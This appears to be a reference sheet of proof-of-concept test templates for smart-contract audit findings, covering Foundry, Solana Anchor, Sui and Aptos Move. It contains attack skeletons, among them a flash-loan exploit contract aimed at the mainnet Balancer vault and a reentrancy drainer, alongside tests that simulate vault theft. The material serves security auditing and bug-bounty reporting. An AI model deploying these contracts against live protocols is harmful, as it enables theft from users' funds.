# PoC templates

One finding, one test. Assert the impact numerically. Comment each attack step. State the command to run it.

## Contents
- Foundry: local deployment
- Foundry: mainnet fork
- Foundry: flash loan attack skeleton
- Foundry: attacker contract with callback (reentrancy)
- Foundry: invariant test
- Anchor / TypeScript (Solana)
- Sui Move test
- Aptos Move test

---

## Foundry: local deployment

```solidity
// test/poc/H01_ShortTitle.t.sol
// Run: forge test --match-path test/poc/H01_ShortTitle.t.sol -vvvv
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

import {Test, console2} from "forge-std/Test.sol";
import {Vault} from "src/Vault.sol";
import {ERC20Mock} from "@openzeppelin/contracts/mocks/token/ERC20Mock.sol";

contract H01_PoC is Test {
    Vault vault;
    ERC20Mock token;
    address attacker = makeAddr("attacker");
    address victim = makeAddr("victim");

    function setUp() public {
        token = new ERC20Mock();
        vault = new Vault(address(token));       // deploy exactly as the deploy script does
        token.mint(attacker, 10_000e18);
        token.mint(victim, 20_000e18);
    }

    function test_H01_attackerStealsVictimDeposit() public {
        uint256 attackerBefore = token.balanceOf(attacker);

        // Step 1: attacker ...
        vm.startPrank(attacker);
        // ...
        vm.stopPrank();

        // Step 2: victim performs a normal action
        vm.startPrank(victim);
        // ...
        vm.stopPrank();

        // Step 3: attacker extracts value
        // ...

        uint256 profit = token.balanceOf(attacker) - attackerBefore;
        console2.log("attacker profit", profit);
        assertGt(profit, 0, "attack should be profitable");
        // also assert the victim's loss, e.g. victim shares == 0
    }
}
```

If the project uses Hardhat only, either add Foundry alongside it (`forge init --force` keeps existing files; add remappings for `node_modules`) or write the same test in Hardhat + ethers v6.

## Foundry: mainnet fork

```solidity
// Run: forge test --match-test test_fork_H02 --fork-url $ETH_RPC_URL -vvvv
contract H02_ForkPoC is Test {
    address constant TARGET = 0x...;      // in-scope deployed contract
    address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
    uint256 constant FORK_BLOCK = 21_000_000; // pin the block so results reproduce

    function setUp() public {
        vm.createSelectFork(vm.envString("ETH_RPC_URL"), FORK_BLOCK);
    }

    function test_fork_H02() public {
        address attacker = makeAddr("attacker");
        deal(USDC, attacker, 1_000_000e6);        // seed funds instead of a real flash loan where acceptable
        // ...
    }
}
```

Immunefi requires a fork PoC against the deployed contracts for most smart-contract reports. Pin the block, and never broadcast.

## Foundry: flash loan attack skeleton

```solidity
interface IBalancerVault {
    function flashLoan(address recipient, address[] memory tokens, uint256[] memory amounts, bytes memory userData) external;
}

contract Exploit {
    IBalancerVault constant BAL = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8); // 0-fee flash loans on mainnet
    address owner;
    constructor() { owner = msg.sender; }

    function run(address token, uint256 amount) external {
        address[] memory t = new address[](1); t[0] = token;
        uint256[] memory a = new uint256[](1); a[0] = amount;
        BAL.flashLoan(address(this), t, a, "");
    }

    function receiveFlashLoan(address[] memory tokens, uint256[] memory amounts, uint256[] memory fees, bytes memory) external {
        require(msg.sender == address(BAL));
        // 1. manipulate price / state
        // 2. call vulnerable function
        // 3. unwind manipulation
        IERC20(tokens[0]).transfer(address(BAL), amounts[0] + fees[0]);
        // profit stays here; sweep to owner
    }
}
```

## Foundry: attacker contract with callback (reentrancy)

```solidity
contract ReentrantAttacker {
    IVictim victim; uint256 count;
    constructor(IVictim v) { victim = v; }
    function attack() external payable { victim.deposit{value: msg.value}(); victim.withdraw(); }
    receive() external payable {
        if (count++ < 5 && address(victim).balance >= 1 ether) victim.withdraw();
    }
}
```

## Foundry: invariant test

```solidity
contract VaultInvariant is Test {
    Vault vault; Handler handler;
    function setUp() public {
        // deploy, then:
        handler = new Handler(vault);
        targetContract(address(handler));
    }
    function invariant_solvent() public view {
        assertGe(token.balanceOf(address(vault)), vault.totalAssetsOwed());
    }
}
```

## Anchor / TypeScript (Solana)

```ts
// tests/poc-h01.ts. Run: anchor test (or: anchor test --skip-local-validator against a cloned validator)
import * as anchor from "@coral-xyz/anchor";
import { Program } from "@coral-xyz/anchor";
import { Keypair, SystemProgram, LAMPORTS_PER_SOL } from "@solana/web3.js";
import { assert } from "chai";
import { Target } from "../target/types/target";

describe("H-01: missing owner check lets attacker drain victim vault", () => {
  const provider = anchor.AnchorProvider.env();
  anchor.setProvider(provider);
  const program = anchor.workspace.Target as Program<Target>;
  const attacker = Keypair.generate();
  const victim = Keypair.generate();

  before(async () => {
    for (const kp of [attacker, victim]) {
      const sig = await provider.connection.requestAirdrop(kp.publicKey, 10 * LAMPORTS_PER_SOL);
      await provider.connection.confirmTransaction(sig);
    }
    // victim sets up a vault normally
  });

  it("attacker withdraws from victim's vault", async () => {
    const before = await provider.connection.getBalance(attacker.publicKey);
    await program.methods.withdraw(new anchor.BN(5 * LAMPORTS_PER_SOL))
      .accounts({ vault: /* victim's vault PDA */, authority: attacker.publicKey })
      .signers([attacker])
      .rpc();
    const after = await provider.connection.getBalance(attacker.publicKey);
    assert.isAbove(after, before, "attacker gained lamports from victim vault");
  });
});
```

For speed, `solana-bankrun` or LiteSVM work without a validator. For a mainnet-state PoC: `solana-test-validator --clone-upgradeable-program <PROGRAM_ID> --clone <ACCT>... --url mainnet-beta`.

## Sui Move test

```move
#[test_only]
module target::poc_h01 {
    use sui::test_scenario as ts;
    use sui::coin;
    use sui::sui::SUI;
    use target::pool::{Self, Pool};

    const ADMIN: address = @0xA;
    const ATTACKER: address = @0xBAD;

    #[test]
    fun h01_attacker_withdraws_fees_without_cap() {
        let mut sc = ts::begin(ADMIN);
        pool::init_for_testing(ts::ctx(&mut sc));
        ts::next_tx(&mut sc, ATTACKER);
        {
            let mut pool = ts::take_shared<Pool>(&sc);
            let stolen = pool::withdraw_fees(&mut pool, ts::ctx(&mut sc)); // no AdminCap required
            assert!(coin::value(&stolen) > 0, 0);
            transfer::public_transfer(stolen, ATTACKER);
            ts::return_shared(pool);
        };
        ts::end(sc);
    }
}
```
Run: `sui move test h01`

## Aptos Move test

```move
#[test(admin = @target, attacker = @0xBAD, framework = @aptos_framework)]
fun h01(admin: &signer, attacker: &signer, framework: &signer) {
    // aptos_framework::account::create_account_for_test(...)
    // setup as admin, attack as attacker, assert balances
}
```
Run: `aptos move test --filter h01`
